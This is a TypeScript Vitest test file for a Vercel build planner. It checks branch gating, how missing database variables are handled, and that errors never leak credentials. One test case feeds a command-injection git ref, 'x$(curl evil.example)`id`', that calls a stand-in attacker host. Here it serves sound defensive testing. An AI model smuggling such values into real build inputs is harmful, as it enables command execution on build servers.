import { describe, expect, it, vi } from "vitest";
import {
  PRODUCTION_BRANCH,
  describePlan,
  planBuild,
  runPlan,
  type BuildStep,
} from "../vercel-build-plan.mts";

const SECRET_DB = "postgresql://user:s3cretPassDb@ep-db.neon.tech/main?sslmode=require";
const SECRET_DIRECT = "postgresql://user:s3cretPassDirect@ep-direct.neon.tech/main?sslmode=require";

const PRODUCTION_ENV = {
  VERCEL_ENV: "production",
  VERCEL_GIT_COMMIT_REF: "main",
  DATABASE_URL: SECRET_DB,
  DIRECT_URL: SECRET_DIRECT,
};

/** Lấy message của lỗi do fn ném ra; fail test nếu không ném. */
function thrownMessage(fn: () => unknown): string {
  try {
    fn();
  } catch (error) {
    return error instanceof Error ? error.message : String(error);
  }
  throw new Error("expected function to throw");
}

describe("vercel-build-plan", () => {
  describe("planBuild", () => {
    it("runs check, migrate deploy, next build in order on production", () => {
      expect(planBuild(PRODUCTION_ENV)).toEqual(["check-migrations", "migrate-deploy", "next-build"]);
    });

    it.each([
      ["preview", "preview"],
      ["development", "development"],
      ["empty string", ""],
      ["uppercase PRODUCTION", "PRODUCTION"],
      ["capitalised Production", "Production"],
      ["padded production", " production "],
    ])("only runs next build for VERCEL_ENV=%s, without DB variables", (_label, value) => {
      expect(planBuild({ VERCEL_ENV: value })).toEqual(["next-build"]);
    });

    it("only runs next build when VERCEL_ENV is not set", () => {
      expect(planBuild({})).toEqual(["next-build"]);
      expect(planBuild({ VERCEL_ENV: undefined, DATABASE_URL: SECRET_DB })).toEqual(["next-build"]);
    });

    it("exports main as the production branch", () => {
      expect(PRODUCTION_BRANCH).toBe("main");
    });

    it("throws when production has no VERCEL_GIT_COMMIT_REF (vercel --prod from CLI)", () => {
      const env = { ...PRODUCTION_ENV, VERCEL_GIT_COMMIT_REF: undefined };
      const message = thrownMessage(() => planBuild(env));
      expect(message).toContain("VERCEL_GIT_COMMIT_REF");
      expect(message).toContain("main");
      expect(message).not.toContain("s3cretPass");
    });

    it.each([
      ["a PR branch", "feature/T050-drop-note"],
      ["an attacker-chosen ref", "x$(curl evil.example)`id`"],
      ["uppercase MAIN", "MAIN"],
      ["padded main", " main "],
      ["empty", ""],
    ])("throws for production built from %s, without echoing the ref", (_label, ref) => {
      const message = thrownMessage(() => planBuild({ ...PRODUCTION_ENV, VERCEL_GIT_COMMIT_REF: ref }));
      expect(message).toContain("VERCEL_GIT_COMMIT_REF");
      expect(message).toContain("main");
      if (ref.trim() !== "" && ref.trim().toLowerCase() !== "main") expect(message).not.toContain(ref);
      expect(message).not.toContain("evil.example");
      expect(message).not.toContain("s3cretPass");
    });

    it("rejects a non-main ref even when DB variables are missing too", () => {
      const message = thrownMessage(() =>
        planBuild({ VERCEL_ENV: "production", VERCEL_GIT_COMMIT_REF: "feature/x" }),
      );
      expect(message).toContain("VERCEL_GIT_COMMIT_REF");
      expect(message).not.toContain("feature/x");
    });

    it("ignores VERCEL_GIT_COMMIT_REF outside production", () => {
      expect(planBuild({ VERCEL_ENV: "preview", VERCEL_GIT_COMMIT_REF: "feature/x" })).toEqual(["next-build"]);
      expect(planBuild({ VERCEL_GIT_COMMIT_REF: "main" })).toEqual(["next-build"]);
    });

    it("throws naming DATABASE_URL when it is missing on production, without leaking DIRECT_URL", () => {
      const message = thrownMessage(() =>
        planBuild({ VERCEL_ENV: "production", VERCEL_GIT_COMMIT_REF: "main", DIRECT_URL: SECRET_DIRECT }),
      );
      expect(message).toContain("DATABASE_URL");
      expect(message).not.toContain("DIRECT_URL");
      expect(message).not.toContain("s3cretPass");
      expect(message).not.toContain("neon.tech");
    });

    it("throws naming DIRECT_URL when it is missing on production, without leaking DATABASE_URL", () => {
      const message = thrownMessage(() =>
        planBuild({ VERCEL_ENV: "production", VERCEL_GIT_COMMIT_REF: "main", DATABASE_URL: SECRET_DB }),
      );
      expect(message).toContain("DIRECT_URL");
      expect(message).not.toContain("DATABASE_URL");
      expect(message).not.toContain("s3cretPass");
      expect(message).not.toContain("neon.tech");
    });

    it("throws naming both variables when both are missing", () => {
      const message = thrownMessage(() => planBuild({ VERCEL_ENV: "production", VERCEL_GIT_COMMIT_REF: "main" }));
      expect(message).toContain("DATABASE_URL");
      expect(message).toContain("DIRECT_URL");
    });

    it.each([
      ["empty", ""],
      ["whitespace", "   \t"],
    ])("treats a %s DATABASE_URL as missing", (_label, blank) => {
      const message = thrownMessage(() =>
        planBuild({ VERCEL_ENV: "production", VERCEL_GIT_COMMIT_REF: "main", DATABASE_URL: blank, DIRECT_URL: SECRET_DIRECT }),
      );
      expect(message).toContain("DATABASE_URL");
      expect(message).not.toContain("s3cretPass");
    });

    it("treats a blank DIRECT_URL as missing", () => {
      const message = thrownMessage(() =>
        planBuild({ VERCEL_ENV: "production", VERCEL_GIT_COMMIT_REF: "main", DATABASE_URL: SECRET_DB, DIRECT_URL: " " }),
      );
      expect(message).toContain("DIRECT_URL");
      expect(message).not.toContain("s3cretPass");
    });
  });

  describe("describePlan", () => {
    it("describes the production plan without leaking connection strings", () => {
      const text = describePlan(PRODUCTION_ENV, planBuild(PRODUCTION_ENV));
      expect(text).toContain("[taskeo build]");
      expect(text).toContain("VERCEL_ENV=production");
      expect(text).toContain("prisma migrate deploy");
      expect(text).toContain("next build");
      expect(text).toContain("nhánh main");
      expect(text).not.toContain("s3cretPass");
      expect(text).not.toContain("neon.tech");
      expect(text).not.toContain("postgresql://");
    });

    it("says preview does not migrate", () => {
      const env = { VERCEL_ENV: "preview", DATABASE_URL: SECRET_DB };
      const text = describePlan(env, planBuild(env));
      expect(text).toContain("VERCEL_ENV=preview");
      expect(text).toContain("không migrate");
      expect(text).not.toContain("migrate deploy");
      expect(text).not.toContain("s3cretPass");
    });

    it("never echoes the git ref of a non-production build", () => {
      const env = { VERCEL_ENV: "preview", VERCEL_GIT_COMMIT_REF: "feature/secret-branch" };
      expect(describePlan(env, planBuild(env))).not.toContain("secret-branch");
    });

    it("prints development as-is", () => {
      const env = { VERCEL_ENV: "development" };
      expect(describePlan(env, planBuild(env))).toContain("VERCEL_ENV=development");
    });

    it("does not echo an unknown VERCEL_ENV value", () => {
      const env = { VERCEL_ENV: SECRET_DB };
      const text = describePlan(env, planBuild(env));
      expect(text).toContain("VERCEL_ENV=(khác)");
      expect(text).not.toContain("s3cretPass");
    });

    it("marks an unset or empty VERCEL_ENV as not set", () => {
      expect(describePlan({}, ["next-build"])).toContain("VERCEL_ENV=(không đặt)");
      expect(describePlan({ VERCEL_ENV: "" }, ["next-build"])).toContain("VERCEL_ENV=(không đặt)");
    });
  });

  describe("runPlan", () => {
    const ALL: BuildStep[] = ["check-migrations", "migrate-deploy", "next-build"];

    it("runs every step in order and returns 0 when all succeed", async () => {
      const calls: BuildStep[] = [];
      const result = await runPlan(ALL, (step) => {
        calls.push(step);
        return 0;
      });
      expect(calls).toEqual(ALL);
      expect(result).toEqual({ exitCode: 0, failedStep: null });
    });

    it("supports async runners", async () => {
      const runStep = vi.fn(async () => 0);
      const result = await runPlan(ALL, runStep);
      expect(runStep).toHaveBeenCalledTimes(3);
      expect(result.exitCode).toBe(0);
    });

    it("stops at the first non-zero exit code and never runs later steps", async () => {
      const calls: BuildStep[] = [];
      const result = await runPlan(ALL, (step) => {
        calls.push(step);
        return step === "migrate-deploy" ? 3 : 0;
      });
      expect(calls).toEqual(["check-migrations", "migrate-deploy"]);
      expect(result).toEqual({ exitCode: 3, failedStep: "migrate-deploy" });
    });

    it("stops when the first step fails", async () => {
      const runStep = vi.fn((step: BuildStep) => (step === "check-migrations" ? 1 : 0));
      const result = await runPlan(ALL, runStep);
      expect(runStep).toHaveBeenCalledTimes(1);
      expect(result).toEqual({ exitCode: 1, failedStep: "check-migrations" });
    });

    it("turns a thrown error into exit code 1 and stops", async () => {
      const calls: BuildStep[] = [];
      const result = await runPlan(ALL, async (step) => {
        calls.push(step);
        if (step === "check-migrations") throw new Error("boom");
        return 0;
      });
      expect(calls).toEqual(["check-migrations"]);
      expect(result).toEqual({ exitCode: 1, failedStep: "check-migrations" });
    });

    it("returns 0 for an empty plan", async () => {
      const runStep = vi.fn(() => 0);
      expect(await runPlan([], runStep)).toEqual({ exitCode: 0, failedStep: null });
      expect(runStep).not.toHaveBeenCalled();
    });
  });
});
